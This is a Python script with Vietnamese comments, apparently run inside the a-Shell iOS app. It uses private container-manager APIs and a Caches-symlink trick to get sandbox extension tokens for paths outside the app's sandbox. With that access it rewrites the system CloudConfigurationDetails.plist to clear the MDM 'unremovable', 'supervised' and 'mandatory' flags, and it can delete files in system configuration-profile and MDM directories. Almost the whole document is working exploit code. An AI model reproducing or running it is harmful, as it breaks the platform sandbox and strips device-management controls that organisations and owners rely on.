#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
mdm_fix.py v3 — nghiên cứu MDM trên thiết bị của bạn.

Sửa v3 so với v2:
  A. _cleanup() an toàn:
     - Chỉ unlink symlink (do mình tạo)
     - Library/Caches là dir thật -> rename sang .wq-saved-<ts>, KHÔNG xoá
     - Ghi marker file để phục hồi nếu crash giữa swap
     - _prepare_swap() dời dir thật trước khi symlink
  B. _grant_opens_strict():
     - Chỉ trả True khi open() thực sự thành công
     - ENOENT, EPERM, EACCES → False hết
     - Không còn báo "grant OK" sai
  C. Quản lý bộ nhớ native:
     - container_copy_sandbox_token → c_void_p + libc.free
     - container_copy_path → c_void_p + libc.free
     - xpc_string_create → KHÔNG xpc_release (tránh double-free với private API)

Target mặc định: SystemGroup (worse_query mở được)
Target mobile/Library: ngoài worse_query, dùng --try-mobile-library để test.

Không backup file đích. Chỉ dùng trên thiết bị bạn sở hữu hợp pháp.
"""

import os, sys, ctypes, shutil, plistlib, argparse, time

GROUP_ID = "group.AsheKube.a-Shell"
_APPNAME = None
CACHES = None
FLAGS = [("std", 0x0000008000000000), ("legacy", 0x0000008100000000)]

DEFAULT_PLIST = (
    "/private/var/containers/Shared/SystemGroup/"
    "systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles/"
    "CloudConfigurationDetails.plist"
)

MOBILE_LIBRARY_PATH = (
    "/private/var/mobile/Library/ConfigurationProfiles/"
    "CloudConfigurationDetails.plist"
)

KEEP_CC = {
    "AutoAdvanceSetup": True,
    "AwaitDeviceConfigured": False,
    "CloudConfigurationUIComplete": True,
    "ConfigurationWasApplied": True,
    "IsCloudConfigurationMandatory": False,
    "IsMandatory": False,
    "IsMDMUnremovable": False,
    "IsMultiUser": False,
    "IsReturnToService": False,
    "IsSupervised": False,
    "PostSetupProfileWasInstalled": True,
}
UNREMOVABLE_KEY = "IsMDMUnremovable"
CLOUD_KEY = "CloudConfiguration"

EXTERNAL_DIRS = [
    "/private/var/mobile/Library/ConfigurationProfiles",
    "/private/var/mobile/Library/Managed Preferences",
    "/private/var/db/ConfigurationProfiles",
    "/private/var/db/ConfigurationProfiles/Store",
    "/private/var/db/MDM",
    "/private/var/root/Library/ConfigurationProfiles",
    "/private/var/root/Library/Managed Preferences",
]
STUB_SUFFIXES = (".stub",)

TRACE = False

# ---------- FIX A: trạng thái Caches swap an toàn ----------
_CACHES_SAVED_PATH = None
_MARKER_NAME = ".wq_caches_swap_marker"

def _marker_path():
    if not CACHES:
        return None
    return os.path.join(os.path.dirname(CACHES), _MARKER_NAME)

def _find_saved_caches():
    """Tìm .wq-saved-* còn sót từ lần chạy trước."""
    if not CACHES:
        return None
    parent = os.path.dirname(CACHES)
    base = os.path.basename(CACHES)
    try:
        for name in sorted(os.listdir(parent)):
            if name.startswith(base + ".wq-saved-"):
                full = os.path.join(parent, name)
                if os.path.isdir(full) and not os.path.islink(full):
                    return full
    except OSError:
        pass
    return None

def trace(msg):
    if TRACE:
        print(f"[TRACE] {msg}", flush=True)

def action(msg):
    print(f"[ACTION] {msg}", flush=True)

_cm = _xpc = _sb = _libc = None

def _load():
    global _cm, _xpc, _sb, _libc
    if _cm is not None:
        return
    _cm = ctypes.CDLL("/usr/lib/system/libsystem_containermanager.dylib")
    _xpc = ctypes.CDLL("/usr/lib/system/libxpc.dylib")
    _sb = ctypes.CDLL("/usr/lib/system/libsystem_sandbox.dylib")
    _libc = ctypes.CDLL("/usr/lib/libSystem.B.dylib")

    _cm.container_query_create.restype = ctypes.c_void_p
    _cm.container_query_create.argtypes = []
    _cm.container_query_set_class.restype = None
    _cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_set_group_identifiers.restype = None
    _cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
    _cm.container_query_operation_set_part.restype = None
    _cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_operation_set_flags.restype = None
    _cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
    _cm.container_query_get_single_result.restype = ctypes.c_void_p
    _cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
    _cm.container_query_free.restype = None
    _cm.container_query_free.argtypes = [ctypes.c_void_p]

    # FIX C: c_void_p + free() sau khi copy bytes
    _cm.container_copy_sandbox_token.restype = ctypes.c_void_p
    _cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
    if hasattr(_cm, "container_copy_path"):
        _cm.container_copy_path.restype = ctypes.c_void_p
        _cm.container_copy_path.argtypes = [ctypes.c_void_p]

    _xpc.xpc_string_create.restype = ctypes.c_void_p
    _xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
    # KHÔNG khai báo xpc_release - tránh double-free risk (xem comment dưới)

    _sb.sandbox_extension_consume.restype = ctypes.c_int64
    _sb.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
    _sb.sandbox_extension_release.restype = ctypes.c_int
    _sb.sandbox_extension_release.argtypes = [ctypes.c_int64]

    _libc.free.restype = None
    _libc.free.argtypes = [ctypes.c_void_p]

def _copy_token_bytes(result):
    """Lấy sandbox token + free() native buffer. FIX C."""
    if _cm is None or _libc is None:
        return None
    tok_ptr = _cm.container_copy_sandbox_token(result)
    if not tok_ptr:
        return None
    try:
        return ctypes.string_at(tok_ptr)
    finally:
        _libc.free(tok_ptr)

def _copy_path_bytes(result):
    """Lấy container path + free() native buffer. FIX C."""
    if not hasattr(_cm, "container_copy_path") or _libc is None:
        return None
    p_ptr = _cm.container_copy_path(result)
    if not p_ptr:
        return None
    try:
        return ctypes.string_at(p_ptr)
    finally:
        _libc.free(p_ptr)

def resolve_appname():
    global _APPNAME, CACHES
    if _APPNAME is not None:
        return _APPNAME
    _load()
    if not hasattr(_cm, "container_copy_path"):
        return None
    for fl in (0x0000008000000000, 0x0000008100000000, 0):
        q = _cm.container_query_create()
        if not q:
            continue
        ident = _xpc.xpc_string_create(GROUP_ID.encode())
        if not ident:
            _cm.container_query_free(q)
            continue
        try:
            _cm.container_query_set_class(q, 7)
            _cm.container_query_set_group_identifiers(q, ident)
            _cm.container_query_operation_set_part(q, 3)
            _cm.container_query_operation_set_flags(q, fl)
            r = _cm.container_query_get_single_result(q)
            if r:
                p = _copy_path_bytes(r)
                if p:
                    path = p.decode()
                    if path.startswith("/var/"):
                        path = "/private" + path
                    _APPNAME = path
                    CACHES = f"{_APPNAME}/Library/Caches"
                    trace(f"resolved AppGroup path: {_APPNAME} (fl=0x{fl:x})")
                    return _APPNAME
        finally:
            _cm.container_query_free(q)
            # FIX C: không xpc_release ident - xem ghi chú cuối file
    trace("cannot resolve AppGroup")
    return None

# ============================================================
# FIX A: _cleanup + _prepare_swap an toàn
# ============================================================

def _cleanup():
    """
    FIX A: Chỉ unlink symlink, KHÔNG rmtree dir thật.
    Khôi phục .wq-saved-* nếu Caches đã bị dời.
    """
    global _CACHES_SAVED_PATH
    if not CACHES:
        return
    # 1. Chỉ unlink symlink do mình tạo
    try:
        if os.path.islink(CACHES):
            os.unlink(CACHES)
            trace(f"cleanup: unlinked symlink {CACHES}")
    except OSError as e:
        trace(f"cleanup unlink: {e}")
    # 2. Khôi phục saved dir nếu Caches đang trống
    saved = _CACHES_SAVED_PATH or _find_saved_caches()
    if saved and os.path.isdir(saved):
        try:
            if not os.path.lexists(CACHES):
                os.rename(saved, CACHES)
                trace(f"cleanup: restored {saved} -> {CACHES}")
                _CACHES_SAVED_PATH = None
        except OSError as e:
            trace(f"cleanup restore: {e}")
    # 3. Xoá marker (chỉ khi Caches đã ổn)
    marker = _marker_path()
    try:
        if marker and os.path.exists(marker) and not os.path.islink(CACHES):
            os.unlink(marker)
    except OSError:
        pass

def _prepare_swap(target):
    """
    FIX A: Chuẩn bị symlink Caches -> target.
    - Nếu Caches là dir thật: rename sang .wq-saved-<ts> (KHÔNG xoá)
    - Nếu Caches là symlink cũ: unlink
    - Ghi marker để phục hồi nếu crash
    """
    global _CACHES_SAVED_PATH
    _cleanup()
    try:
        os.makedirs(os.path.dirname(CACHES), exist_ok=True)
    except OSError:
        return False
    # Dir thật → rename (không xoá)
    if os.path.isdir(CACHES) and not os.path.islink(CACHES):
        ts = int(time.time() * 1000)
        saved = f"{CACHES}.wq-saved-{ts}"
        try:
            os.rename(CACHES, saved)
            _CACHES_SAVED_PATH = saved
            marker = _marker_path()
            try:
                with open(marker, "w") as f:
                    f.write(saved)
            except OSError:
                pass
            trace(f"prepare: moved real Caches -> {saved}")
        except OSError as e:
            trace(f"prepare: rename fail {e}")
            return False
    # Symlink
    try:
        os.symlink(target, CACHES)
        trace(f"prepare: symlink {CACHES} -> {target}")
        return True
    except OSError as e:
        trace(f"prepare: symlink fail {e}")
        # Nếu đã dời mà symlink fail → khôi phục
        if _CACHES_SAVED_PATH and os.path.isdir(_CACHES_SAVED_PATH):
            try:
                os.rename(_CACHES_SAVED_PATH, CACHES)
                _CACHES_SAVED_PATH = None
            except OSError:
                pass
        return False

# ============================================================
# FIX B: _grant_opens_strict — chỉ True nếu open() thành công
# ============================================================

def _grant_opens_strict(path):
    """
    FIX B: Verify token THẬT SỰ mở được path.
    Chỉ trả True nếu os.open(path, O_RDONLY) thành công.
    ENOENT/EPERM/EACCES/OSError khác → False (strict).
    """
    try:
        fd = os.open(path, os.O_RDONLY)
        os.close(fd)
        trace(f"_grant_opens_strict: OK {path}")
        return True
    except PermissionError as e:
        trace(f"_grant_opens_strict: PERM errno={e.errno} {path}")
        return False
    except FileNotFoundError:
        trace(f"_grant_opens_strict: ENOENT {path}")
        return False
    except OSError as e:
        trace(f"_grant_opens_strict: OSError {e} {path}")
        return False

# ============================================================
# grant với FIX A + B + C
# ============================================================

def grant(path):
    trace(f"grant start: {path}")
    if resolve_appname() is None:
        trace("grant: no AppGroup")
        return None
    _load()
    path = os.path.abspath(path)
    if path.startswith("/var/"):
        path = "/private" + path
    if not os.path.isdir(_APPNAME):
        trace(f"AppGroup path not dir: {_APPNAME}")
        return None

    for _name, fl in FLAGS:
        if not _prepare_swap(path):
            continue
        try:
            q = _cm.container_query_create()
            if not q:
                continue
            ident = _xpc.xpc_string_create(GROUP_ID.encode())
            if not ident:
                _cm.container_query_free(q)
                continue
            try:
                _cm.container_query_set_class(q, 7)
                _cm.container_query_set_group_identifiers(q, ident)
                _cm.container_query_operation_set_part(q, 3)
                _cm.container_query_operation_set_flags(q, fl)
                r = _cm.container_query_get_single_result(q)
                if not r:
                    trace(f"grant: no result fl=0x{fl:x}")
                    continue
                tok = _copy_token_bytes(r)
                if not tok:
                    trace(f"grant: no token fl=0x{fl:x}")
                    continue
                h = _sb.sandbox_extension_consume(tok)
                if h < 0:
                    trace(f"grant: consume h={h} fl=0x{fl:x}")
                    continue
                # FIX B: strict verify — chỉ chấp nhận nếu open() OK
                if _grant_opens_strict(path):
                    trace(f"grant OK: h={h} fl=0x{fl:x}")
                    return h
                trace(f"grant: token fl=0x{fl:x} KHÔNG mở được {path}")
                _sb.sandbox_extension_release(h)
            finally:
                _cm.container_query_free(q)
        finally:
            _cleanup()
    trace(f"grant FAIL: {path} (đã thử {len(FLAGS)} flags)")
    return None

def release(h):
    if h and h >= 0:
        _sb.sandbox_extension_release(h)

def read_bytes(path):
    trace(f"read_bytes: {path}")
    parent = os.path.dirname(os.path.abspath(path))
    h = grant(parent)
    if h is None:
        raise PermissionError(f"cannot grant sandbox for {parent}")
    try:
        with open(path, "rb") as f:
            data = f.read()
        trace(f"read_bytes OK: {path} -> {len(data)} bytes")
        return data
    finally:
        release(h)

def atomic_write_bytes(path, data):
    trace(f"atomic_write: {path} ({len(data)} bytes)")
    parent = os.path.dirname(os.path.abspath(path))
    h = grant(parent)
    if h is None:
        raise PermissionError(f"cannot grant sandbox for {parent}")
    base = os.path.basename(path)
    tmp = os.path.join(parent, f".{base}.tmp.{os.getpid()}")
    try:
        with open(tmp, "wb") as f:
            f.write(data)
            try:
                f.flush()
                os.fsync(f.fileno())
            except OSError:
                pass
        os.replace(tmp, path)
        trace(f"atomic_write OK: {path}")
        return len(data)
    finally:
        try:
            if os.path.exists(tmp):
                os.unlink(tmp)
        except OSError:
            pass
        release(h)

def write_bytes(path, data):
    return atomic_write_bytes(path, data)

def path_exists(path):
    trace(f"path_exists: {path}")
    parent = os.path.dirname(os.path.abspath(path))
    h = grant(parent)
    if h is None:
        trace(f"path_exists: cannot grant {parent}")
        return False
    try:
        try:
            os.stat(path)
            trace(f"path_exists {path} -> True")
            return True
        except FileNotFoundError:
            trace(f"path_exists {path} -> False (ENOENT)")
            return False
        except PermissionError as e:
            trace(f"path_exists {path} -> False (PERM errno={e.errno})")
            return False
        except OSError as e:
            trace(f"path_exists {path} -> False (OSError {e})")
            return False
    finally:
        release(h)

def list_dir(path):
    trace(f"list_dir: {path}")
    h = grant(path)
    if h is None:
        raise PermissionError(f"cannot grant sandbox for {path}")
    try:
        out = []
        for name in sorted(os.listdir(path)):
            fp = os.path.join(path, name)
            try:
                st = os.lstat(fp)
                if os.path.isdir(fp) and not os.path.islink(fp):
                    kind = "d"
                elif os.path.islink(fp):
                    kind = "l"
                else:
                    kind = "-"
                out.append((name, kind, st.st_size))
            except OSError:
                out.append((name, "?", 0))
        trace(f"list_dir OK: {path} -> {len(out)} items")
        return out
    finally:
        release(h)

def remove_file(path):
    trace(f"remove_file: {path}")
    parent = os.path.dirname(os.path.abspath(path))
    h = grant(parent)
    if h is None:
        raise PermissionError(f"cannot grant sandbox for {parent}")
    try:
        if os.path.isdir(path) and not os.path.islink(path):
            shutil.rmtree(path)
        else:
            os.unlink(path)
        trace(f"remove_file OK: {path}")
    finally:
        release(h)

def detect_fmt(raw):
    return plistlib.FMT_BINARY if raw.startswith(b"bplist00") else plistlib.FMT_XML

def collect_key(obj, key, path="", out=None):
    if out is None:
        out = []
    if isinstance(obj, dict):
        for k, v in obj.items():
            p = f"{path}.{k}" if path else k
            if k == key:
                out.append((p, v))
            collect_key(v, key, p, out)
    elif isinstance(obj, list):
        for i, it in enumerate(obj):
            collect_key(it, key, f"{path}[{i}]", out)
    return out

def force_false_paths(obj, key, found, path=""):
    if isinstance(obj, dict):
        for k, v in obj.items():
            p = f"{path}.{k}" if path else k
            if k == key:
                if v is not False:
                    found.append((p, v))
                    obj[k] = False
            else:
                force_false_paths(v, key, found, p)
    elif isinstance(obj, list):
        for i, it in enumerate(obj):
            force_false_paths(it, key, found, f"{path}[{i}]")
    return found

def find_target_dicts(root):
    targets = []
    if not isinstance(root, dict):
        return targets
    cc = root.get(CLOUD_KEY)
    if isinstance(cc, dict) and any(k in cc for k in KEEP_CC):
        targets.append((cc, f".{CLOUD_KEY}"))
    if any(k in root for k in KEEP_CC):
        targets.append((root, "(root)"))
    return targets

def whitelist_dict(d, keep_map):
    removed, added, changed = [], [], []
    for k in list(d.keys()):
        if k not in keep_map:
            removed.append(k)
            del d[k]
    for k, v in keep_map.items():
        if k not in d:
            d[k] = v
            added.append(k)
        elif d[k] != v:
            changed.append((k, d[k], v))
            d[k] = v
    return removed, added, changed

def verify_unremovable(root):
    positions = collect_key(root, UNREMOVABLE_KEY)
    bad = [(p, v) for p, v in positions if v is not False]
    cc = root.get(CLOUD_KEY)
    cc_present = isinstance(cc, dict)
    cc_val = cc.get(UNREMOVABLE_KEY) if cc_present else None
    reasons = []
    if bad:
        reasons.append(f"{len(bad)} vị trí {UNREMOVABLE_KEY} != False")
    if cc_present and cc_val is not False:
        reasons.append(f"{CLOUD_KEY}.{UNREMOVABLE_KEY} != False (={cc_val!r})")
    if not positions and not cc_present:
        reasons.append(f"không tìm thấy {UNREMOVABLE_KEY} hay {CLOUD_KEY}")
    return (not reasons), {
        "positions": positions, "bad": bad,
        "cc_present": cc_present, "cc_value": cc_val, "reasons": reasons,
    }

def verify_whitelist(root):
    reasons = []
    targets = find_target_dicts(root)
    if not targets:
        return False, {"reasons": ["không tìm thấy dict target"], "targets": []}
    reports = []
    for d, label in targets:
        extra = [k for k in d.keys() if k not in KEEP_CC]
        missing = [k for k in KEEP_CC if k not in d]
        wrong = [(k, d[k], KEEP_CC[k]) for k in KEEP_CC if k in d and d[k] != KEEP_CC[k]]
        if extra:
            reasons.append(f"{label}: còn key lạ {extra}")
        if missing:
            reasons.append(f"{label}: thiếu key {missing}")
        if wrong:
            reasons.append(f"{label}: sai giá trị {wrong}")
        reports.append({
            "label": label, "keys": list(d.keys()),
            "extra": extra, "missing": missing, "wrong": wrong,
        })
    return (not reasons), {"reasons": reasons, "targets": reports}

def phase1_set_unremovable(path, raw, root, dry_run=False):
    print("\n" + "=" * 60)
    print("[PHASE 1] Đặt IsMDMUnremovable = False và LƯU NGAY")
    print("=" * 60)
    action(f"PHASE 1 bắt đầu: {path}")
    before = collect_key(root, UNREMOVABLE_KEY)
    print(f"[*] {UNREMOVABLE_KEY} trước: {len(before)} vị trí")
    for p, v in before:
        print(f"      {p} = {v!r}")

    changed_paths = []
    force_false_paths(root, UNREMOVABLE_KEY, changed_paths)
    any_change = False
    for p, old in changed_paths:
        action(f"Set {UNREMOVABLE_KEY}=False tại {p} (cũ={old!r})")
        any_change = True

    cc = root.get(CLOUD_KEY)
    cc_created = False
    if not isinstance(cc, dict):
        root[CLOUD_KEY] = {UNREMOVABLE_KEY: False}
        cc_created = True
        any_change = True
        action(f"Tạo {CLOUD_KEY} với {UNREMOVABLE_KEY}=False")
    else:
        if UNREMOVABLE_KEY not in cc:
            cc[UNREMOVABLE_KEY] = False
            any_change = True
            action(f"Thêm {CLOUD_KEY}.{UNREMOVABLE_KEY}=False")

    if not any_change:
        action("Phase 1: không có thay đổi (đã đúng sẵn)")

    wrote = 0
    root_after = root
    raw_after = raw
    if any_change and not dry_run:
        out = plistlib.dumps(root, fmt=detect_fmt(raw))
        action(f"Ghi Phase 1: {len(out)} bytes → {path}")
        wrote = write_bytes(path, out)
        raw_after = read_bytes(path)
        root_after = plistlib.loads(raw_after)
        action(f"Đọc lại Phase 1: {len(raw_after)} bytes, parse OK")
    elif any_change and dry_run:
        out = plistlib.dumps(root, fmt=detect_fmt(raw))
        action(f"DRY-RUN Phase 1: sẽ ghi {len(out)} bytes")

    ok_un, info_un = verify_unremovable(root_after)
    print(f"[*] {UNREMOVABLE_KEY} sau: {len(info_un['positions'])} vị trí")
    for p, v in info_un["positions"]:
        print(f"      {p} = {v!r}")
    if ok_un:
        print("[PHASE 1 SUCCESS] IsMDMUnremovable=False verify PASS.")
        st = "SUCCESS"
    else:
        print(f"[PHASE 1 FAILED] {info_un['reasons']}")
        st = "FAILED"
    return {
        "status": st, "changed": [p for p, _ in changed_paths],
        "wrote": wrote, "cc_created": cc_created, "verify": info_un,
        "root_after": root_after, "raw_after": raw_after,
    }

def phase2_whitelist(path, root, raw_current, dry_run=False):
    print("\n" + "=" * 60)
    print("[PHASE 2] WHITELIST STRICT CloudConfigurationDetails.plist")
    print("=" * 60)
    action(f"PHASE 2 bắt đầu: {path}")
    print("[*] Key được giữ + giá trị cố định:")
    for k, v in KEEP_CC.items():
        print(f"      {k} = {v!r}")

    targets = find_target_dicts(root)
    if not targets:
        print("[!] Không tìm thấy dict target.")
        return {"status": "FAILED", "reason": "no_target", "verify": None}

    print(f"\n[*] Tìm thấy {len(targets)} dict target:")
    total_removed, total_added, total_changed = {}, {}, {}
    for d, label in targets:
        print(f"\n  --- {label} ({len(d)} key hiện có) ---")
        print(f"      key hiện có: {list(d.keys())}")
        removed, added, changed = whitelist_dict(d, KEEP_CC)
        total_removed[label] = removed
        total_added[label] = added
        total_changed[label] = changed

        action(f"Whitelist {label}: xoá {len(removed)} key")
        for k in removed:
            action(f"  xoá key {label}.{k}")
        if added:
            action(f"Whitelist {label}: thêm {len(added)} key")
            for k in added:
                action(f"  thêm key {label}.{k} = {KEEP_CC[k]!r}")
        if changed:
            action(f"Whitelist {label}: sửa {len(changed)} giá trị")
            for k, old, new in changed:
                action(f"  sửa {label}.{k}: {old!r} → {new!r}")

    wrote = 0
    root_after = root
    if not dry_run:
        out = plistlib.dumps(root, fmt=detect_fmt(raw_current))
        action(f"Ghi Phase 2: {len(out)} bytes → {path}")
        wrote = write_bytes(path, out)
        raw2 = read_bytes(path)
        root_after = plistlib.loads(raw2)
        action(f"Đọc lại Phase 2: {len(raw2)} bytes")
    else:
        action("DRY-RUN Phase 2: không ghi")

    ok_wl, info_wl = verify_whitelist(root_after)
    ok_un, info_un = verify_unremovable(root_after)
    print(f"\n[*] Verify whitelist: {'PASS' if ok_wl else 'FAIL'}")
    for r in info_wl["reasons"]:
        print(f"      ! {r}")
    for t in info_wl["targets"]:
        print(f"      {t['label']}: keys={t['keys']}")
    print(f"[*] Verify IsMDMUnremovable: {'PASS' if ok_un else 'FAIL'} "
          f"value={info_un['cc_value']!r}")

    if ok_wl and ok_un:
        print(f"\n[SUCCESS] Phase 2 PASS: {path}")
        st = "SUCCESS"
    else:
        print(f"\n[PARTIAL] Phase 2 đã ghi nhưng verify chưa PASS: {path}")
        st = "PARTIAL"
    return {
        "status": st, "wrote": wrote,
        "removed_by_target": total_removed,
        "added_by_target": total_added,
        "changed_by_target": total_changed,
        "verify_whitelist": info_wl,
        "verify_unremovable": info_un,
    }

def phase3_external(dry_run=False, clean=False):
    print("\n" + "=" * 60)
    print("[PHASE 3] FILE BÊN NGOÀI")
    print("=" * 60)
    print("[!] Tất cả đường dẫn dưới đây NGOÀI worse_query:")
    print("    - /private/var/mobile/Library/* — đất hotd0g")
    print("    - /private/var/db/* — root-owned")
    print("    - /private/var/root/* — root-owned")
    print("    → tất cả sẽ fail 'không tồn tại/không grant được'\n")
    action(f"PHASE 3 bắt đầu: clean={clean} dry_run={dry_run}")
    if not clean:
        print("[*] Chế độ LIỆT KÊ (chưa xoá). Thêm --clean-external để xoá.")
    else:
        print("[*] Chế độ CLEAN — sẽ xoá .stub và file dưới Store/.")
    if dry_run:
        print("[*] DRY-RUN: không ghi/xoá gì.")

    summary = {"listed": {}, "deleted": [], "errors": []}
    stub_targets, store_candidates = [], []

    for base in EXTERNAL_DIRS:
        print(f"\n=== {base} ===")
        trace(f"check external dir: {base}")
        if not path_exists(base):
            print("  [!] không tồn tại/không grant được (ngoài worse_query — bình thường)")
            summary["listed"][base] = None
            continue
        try:
            items = list_dir(base)
        except Exception as e:
            print(f"  [!] lỗi list: {e}")
            summary["listed"][base] = None
            summary["errors"].append(f"{base}: {e}")
            continue
        summary["listed"][base] = items
        if not items:
            print("  (rỗng)")
        for name, kind, size in items:
            print(f"  {kind} {size:>9} {name}")
            full = os.path.join(base, name)
            if kind == "-" and any(name.endswith(s) for s in STUB_SUFFIXES):
                stub_targets.append(full)
            if base.endswith("/Store") and kind == "-" and name != "CloudConfigurationDetails.plist":
                store_candidates.append(full)

    print("\n--- ỨNG VIÊN XOÁ ---")
    print("  [.stub file]:")
    for p in stub_targets:
        print(f"    - {p}")
    if not stub_targets:
        print("    (không có)")
    print("  [.plist trong Store/]:")
    for p in store_candidates:
        print(f"    - {p}")
    if not store_candidates:
        print("    (không có)")

    if not clean:
        print("\n[*] Chưa xoá. Chạy lại với --clean-external để xoá.")
        return summary

    for p in stub_targets + store_candidates:
        if dry_run:
            action(f"DRY-RUN: sẽ xoá {p}")
            continue
        try:
            action(f"Xoá {p}")
            remove_file(p)
            print(f"  [+] đã xoá: {p}")
            summary["deleted"].append(p)
        except Exception as e:
            print(f"  [!] lỗi xoá {p}: {e}")
            summary["errors"].append(f"{p}: {e}")
    return summary

def process(path, dry_run=False, verify_only=False,
            phase1_only=False, phase2_only=False, plan_only=False,
            skip_external=False, clean_external=False):
    print(f"\n{'#' * 60}")
    print(f"[*] FILE: {path}")
    print(f"{'#' * 60}")
    action(f"Bắt đầu xử lý file: {path}")

    if not path_exists(path):
        print(f"[!] Không tồn tại/không truy cập: {path}")
        return {"status": "FAILED", "reason": "not_found"}

    try:
        raw = read_bytes(path)
        root = plistlib.loads(raw)
    except Exception as e:
        print(f"[!] Lỗi đọc/parse: {e}")
        return {"status": "FAILED", "reason": f"read_parse: {e}"}

    print(f"[+] Đọc {len(raw)} bytes, parse OK "
          f"({'binary' if raw.startswith(b'bplist00') else 'xml'})")
    if not isinstance(root, dict):
        print("[!] Root không phải dict — dừng.")
        return {"status": "FAILED", "reason": "root_not_dict"}

    if verify_only:
        ok_un, info_un = verify_unremovable(root)
        ok_wl, info_wl = verify_whitelist(root)
        print(f"[*] verify-only:")
        print(f"    IsMDMUnremovable: {'PASS' if ok_un else 'FAIL'} "
              f"value={info_un['cc_value']!r}")
        print(f"    Whitelist: {'PASS' if ok_wl else 'FAIL'}")
        for r in info_wl["reasons"]:
            print(f"      ! {r}")
        return {
            "status": "SUCCESS" if (ok_un and ok_wl) else "PARTIAL",
            "verify_unremovable": info_un, "verify_whitelist": info_wl,
            "verify_only": True,
        }

    if plan_only:
        targets = find_target_dicts(root)
        print(f"[PLAN] target dicts: {[label for _, label in targets]}")
        for d, label in targets:
            keys = list(d.keys())
            extra = [k for k in keys if k not in KEEP_CC]
            print(f"  {label}: {len(keys)} key hiện có, "
                  f"{len(extra)} sẽ bị xoá, "
                  f"{len([k for k in KEEP_CC if k not in d])} key sẽ tạo thêm")
            print(f"  sẽ xoá: {extra[:30]}")
            if len(extra) > 30:
                print(f"  ... và {len(extra) - 30} key khác")
        if not skip_external:
            phase3_external(dry_run=True, clean=False)
        return {"status": "SUCCESS", "plan_only": True}

    p1 = None
    if not phase2_only:
        p1 = phase1_set_unremovable(path, raw, root, dry_run=dry_run)
        if p1["status"] != "SUCCESS":
            print("[*] Phase 1 chưa đạt — dừng.")
            return {"status": "FAILED", "phase1": p1, "reason": "phase1_failed"}
        root = p1["root_after"]
        raw = p1["raw_after"]

    if phase1_only:
        print("\n[*] --phase1-only: dừng sau Phase 1.")
        return {"status": "SUCCESS", "phase1": p1, "phase1_only": True}

    p2 = phase2_whitelist(path, root, raw, dry_run=dry_run)
    if p2["status"] == "FAILED":
        return {"status": "FAILED", "phase1": p1, "phase2": p2, "reason": "phase2_failed"}

    p3 = None
    if not skip_external:
        p3 = phase3_external(dry_run=dry_run, clean=clean_external)

    status = "SUCCESS" if p2["status"] == "SUCCESS" else "PARTIAL"
    return {"status": status, "phase1": p1, "phase2": p2, "phase3": p3}

def main():
    ap = argparse.ArgumentParser(prog="mdm_fix.py")
    ap.add_argument("--path", action="append", default=[],
                    help=f"đường dẫn plist (mặc định SystemGroup: {DEFAULT_PLIST})")
    ap.add_argument("--dry-run", action="store_true", help="không ghi/xoá gì")
    ap.add_argument("--verify-only", action="store_true", help="chỉ đọc + verify")
    ap.add_argument("--plan-only", action="store_true", help="chỉ in kế hoạch")
    ap.add_argument("--phase1-only", action="store_true", help="chỉ Phase 1")
    ap.add_argument("--phase2-only", action="store_true", help="chỉ Phase 2")
    ap.add_argument("--skip-external", action="store_true", help="bỏ qua Phase 3")
    ap.add_argument("--clean-external", action="store_true", help="Phase 3 xoá")
    ap.add_argument("--try-mobile-library", action="store_true",
                    help="thử target mobile/Library (dự kiến FAIL)")
    ap.add_argument("--trace", action="store_true", help="in chi tiết")
    args = ap.parse_args()

    global TRACE
    TRACE = args.trace

    if args.try_mobile_library:
        paths = [MOBILE_LIBRARY_PATH]
        print("[*] --try-mobile-library: dùng target mobile/Library (dự kiến FAIL)")
    else:
        paths = args.path or [DEFAULT_PLIST]

    if args.dry_run:
        print("[*] DRY-RUN toàn bộ.")
    if TRACE:
        print("[*] TRACE bật.")

    results = []
    for p in paths:
        r = process(
            p,
            dry_run=args.dry_run,
            verify_only=args.verify_only,
            phase1_only=args.phase1_only,
            phase2_only=args.phase2_only,
            plan_only=args.plan_only,
            skip_external=args.skip_external,
            clean_external=args.clean_external,
        )
        results.append((p, r))

    print("\n" + "=" * 60)
    print("TỔNG KẾT")
    print("=" * 60)
    ok = partial = fail = 0
    for p, r in results:
        st = r.get("status")
        if st == "SUCCESS": ok += 1
        elif st == "PARTIAL": partial += 1
        else: fail += 1
        print(f"  [{st}] {p} — {r.get('reason', '')}")
    print(f"\n  SUCCESS={ok}  PARTIAL={partial}  FAILED={fail}")
    if fail == 0 and partial == 0:
        print("\n[SUCCESS] Hoàn tất.")
        sys.exit(0)
    elif fail == 0:
        print("\n[PARTIAL] Có phần chưa đạt — xem chi tiết.")
        sys.exit(1)
    else:
        print("\n[FAILED] Có lỗi — xem chi tiết.")
        sys.exit(1)

if __name__ == "__main__":
    main()
